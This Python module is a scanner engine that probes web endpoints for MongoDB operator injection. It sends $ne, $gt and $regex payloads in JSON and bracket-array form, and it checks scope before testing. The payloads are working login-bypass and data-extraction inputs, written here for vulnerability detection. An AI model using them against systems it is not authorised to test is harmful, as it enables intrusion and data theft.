"""
NoSQLi Engine - NoSQL (MongoDB-operator) injection attack engine

Tests the dominant real-world NoSQL injection shape: substituting a
MongoDB query operator ($ne/$gt/$regex) for a field's plain scalar value,
via the two request shapes that actually carry a nested operator through
to a MongoDB driver - a JSON body ({"username": {"$ne": null}}) and a
form-encoded/PHP-style bracket-array body (username[$ne]=), since many
Node/Express and PHP body-parsers turn the latter into the same nested
structure a JSON body would. GET query strings can't carry this shape
through a standard urlencode, so this engine only tests POST/PUT/PATCH.

Detection reuses sqli_engine.py's response_delta()/DiffEngine differential-
scoring pattern rather than inventing new comparison logic - same
true/false-pair shape as SQLi's boolean-based test, just with operator
payloads instead of quote-breakout strings.
"""

from typing import Optional, Dict, Any, List

from siorf.utils.logger import Logger
from siorf.utils.http_client import HTTPClient, HTTPResponse
from siorf.detection import BaselineCollector, DiffEngine


# Ordered (context_name, true_operator, false_operator) attempts. Each true
# operator is unconditionally true when actually interpreted as a MongoDB
# query operator by the backend ($ne: null matches any set field, $gt: ""
# matches any non-empty string, $regex: "^" matches any string) but is
# harmless/no-op when a non-vulnerable backend treats it as a literal
# string value instead. The false operator is a literal value practically
# guaranteed not to match anything, for both encodings.
_IMPOSSIBLE_VALUE = "__siorf_nosqli_impossible_value__"
NOSQL_OPERATOR_CONTEXTS = [
    ("ne-null", {"$ne": None}, {"$eq": _IMPOSSIBLE_VALUE}),
    ("gt-empty", {"$gt": ""}, {"$eq": _IMPOSSIBLE_VALUE}),
    ("regex-wildcard", {"$regex": "^"}, {"$eq": _IMPOSSIBLE_VALUE}),
]


class NoSQLiEngine:
    """NoSQL (MongoDB-operator) injection attack engine for SIORF."""

    def __init__(self, config: Optional[Dict[str, Any]] = None):
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        self.http_client = HTTPClient(config=self.config.get("http", {}))

        from siorf.core.attack_engine_base import AttackEngineBase
        self.base = AttackEngineBase(config=config)

    async def test(
        self,
        endpoint: str,
        param: str,
        method: str = "GET",
        session_id: Optional[str] = None,
        body_encodings: Optional[List[str]] = None,
    ) -> Optional[Dict[str, Any]]:
        """
        Test for NoSQL (MongoDB-operator) injection vulnerability.

        Args:
            endpoint: Endpoint URL
            param: Parameter/field name
            method: HTTP method - only POST/PUT/PATCH are testable (see
                module docstring)
            session_id: Optional session identifier
            body_encodings: Optional override of which encodings to try
                ("json", "form"); defaults to both

        Returns:
            Finding dictionary if NoSQL injection detected, None otherwise
        """
        is_valid, reason = await self.base.validate_scope(endpoint)
        if not is_valid:
            self.logger.warning(f"Out of scope: {reason}")
            return None

        if method.upper() not in ("POST", "PUT", "PATCH"):
            return None

        self.logger.info(f"Testing NoSQLi on {endpoint} parameter {param}")

        baseline_collector = BaselineCollector(config=self.config.get("detection", {}))
        baseline = await baseline_collector.collect(endpoint, method, session_id=session_id)
        diff_engine = DiffEngine(config=self.config.get("detection", {}))

        encodings = body_encodings if body_encodings is not None else ["json", "form"]

        for encoding in encodings:
            is_json = encoding == "json"
            for context_name, true_operator, false_operator in NOSQL_OPERATOR_CONTEXTS:
                try:
                    true_response = await self._inject(endpoint, param, true_operator, is_json, session_id)
                    false_response = await self._inject(endpoint, param, false_operator, is_json, session_id)

                    true_diff = diff_engine.diff(baseline, true_response, str(true_operator))
                    false_diff = diff_engine.diff(baseline, false_response, str(false_operator))

                    response_gap = self._response_delta(true_response, false_response)
                    baseline_gap = max(true_diff.structural_diff, false_diff.structural_diff)
                    confidence = min(
                        0.95,
                        max(
                            0.0,
                            (response_gap * 0.65) + (baseline_gap * 0.25) + (true_diff.signature_score * 0.10),
                        ),
                    )

                    # Same 0.15/0.30 gate this session calibrated for
                    # SQLIEngine._test_boolean_based against the identical
                    # response_delta()/DiffEngine formula (see
                    # sqli_engine.py) - kept consistent rather than
                    # re-deriving a separate threshold for a structurally
                    # identical detection shape.
                    if response_gap >= 0.15 and confidence >= 0.30:
                        return {
                            "vulnerability": "nosqli",
                            "type": "mongodb-operator-injection",
                            "injection_context": context_name,
                            "body_encoding": encoding,
                            "endpoint": endpoint,
                            "parameter": param,
                            "payload": str(true_operator),
                            "confidence": confidence,
                            "evidence": {
                                "injection_context": context_name,
                                "body_encoding": encoding,
                                "true_status": true_response.status_code,
                                "false_status": false_response.status_code,
                                "true_length": len(true_response.body or b""),
                                "false_length": len(false_response.body or b""),
                            },
                            "metrics": {
                                "true_structural_diff": true_diff.structural_diff,
                                "false_structural_diff": false_diff.structural_diff,
                                "structural_diff": max(true_diff.structural_diff, false_diff.structural_diff, response_gap),
                                "response_gap": response_gap,
                                "signature": max(true_diff.signature_score, false_diff.signature_score),
                            },
                        }
                except Exception as e:
                    self.logger.debug(f"NoSQLi test failed for {context_name} ({encoding}): {e}")
                    continue

        return None

    async def _inject(
        self,
        endpoint: str,
        param: str,
        operator: Dict[str, Any],
        is_json: bool,
        session_id: Optional[str],
    ) -> HTTPResponse:
        if is_json:
            return await self.http_client.post(endpoint, json={param: operator}, session_id=session_id)
        # Form-encoded PHP-style bracket-array injection: the operator name
        # becomes the field key's bracket suffix, its value becomes the
        # form value - {"$ne": None} becomes key `param[$ne]` with an
        # empty value.
        op_name, op_value = next(iter(operator.items()))
        field_key = f"{param}[{op_name}]"
        field_value = "" if op_value is None else str(op_value)
        return await self.http_client.post(endpoint, data={field_key: field_value}, session_id=session_id)

    def _response_delta(self, true_response: HTTPResponse, false_response: HTTPResponse) -> float:
        # Reuse SQLIEngine's differential-scoring function rather than
        # duplicating it - identical status/size/content/timing formula
        # applies equally well to a true/false operator pair as it does to
        # a true/false SQL boolean pair.
        from .sqli_engine import response_delta
        return response_delta(true_response, false_response)
